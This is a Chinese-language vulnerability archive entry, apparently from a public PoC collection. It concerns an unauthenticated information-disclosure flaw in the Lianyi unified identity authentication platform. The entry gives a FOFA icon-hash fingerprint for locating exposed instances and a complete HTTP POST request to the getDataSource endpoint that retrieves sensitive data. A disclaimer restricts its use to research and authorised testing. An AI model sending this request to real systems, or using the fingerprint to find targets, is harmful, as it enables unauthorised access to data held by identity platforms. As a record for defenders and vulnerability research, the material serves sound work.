---
title: 联奕统一身份认证平台getDataSource存在信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄漏
vendor: ''
product: 联奕统一身份认证平台
published: '2024-03-16'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6439.html
biupoc_url: https://poc.biu.life/ti/LtKUiSVlWgx_UNdSNNtMCDp75t2y-RhFacszri8tlFcm4c39-WNazrsZVE9Kd-4fp58K4trCl5zOZtISCAP52KCHYVv4MOhX8KeV4GKqwf4UlECPIiOlkonm0l6EOA
references:
- https://www.ddpoc.com/DVB-2024-6439.html
---

# 联奕统一身份认证平台getDataSource存在信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LtKUiSVlWgx_UNdSNNtMCDp75t2y-RhFacszri8tlFcm4c39-WNazrsZVE9Kd-4fp58K4trCl5zOZtISCAP52KCHYVv4MOhX8KeV4GKqwf4UlECPIiOlkonm0l6EOA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄漏
- **影响产品**：联奕统一身份认证平台
- **收录日期**：2024-03-16
- **PoC 状态**：Public

## 描述

联奕统一身份认证平台getDataSource 未授权访问,攻击者可通过此漏洞获取敏感信息。

## PoC

```http
## 联奕统一身份认证平台getDataSource存在信息泄露漏洞



联奕统一身份认证平台getDataSource 未授权访问,攻击者可通过此漏洞获取敏感信息。



## fofa



```yaml

icon_hash="772658742"

```



## poc



```yaml

POST /api/bd-mdp/serviceManager/outInterface/getDataSource HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Linux; Android 11; motorola edge 20 fusion) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/101.0.4951.61 Mobile Safari/537.36

Transfer-Encoding: chunked

Accept-Charset: utf-8

Accept-Encoding: gzip, deflate

Connection: close



0

```



![img](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407111939955.png)
```

独立文件：[`pocs/2024/2024_联奕统一身份认证平台getdatasource存在信息泄露漏洞.http`](../../pocs/2024/2024_联奕统一身份认证平台getdatasource存在信息泄露漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6439.html
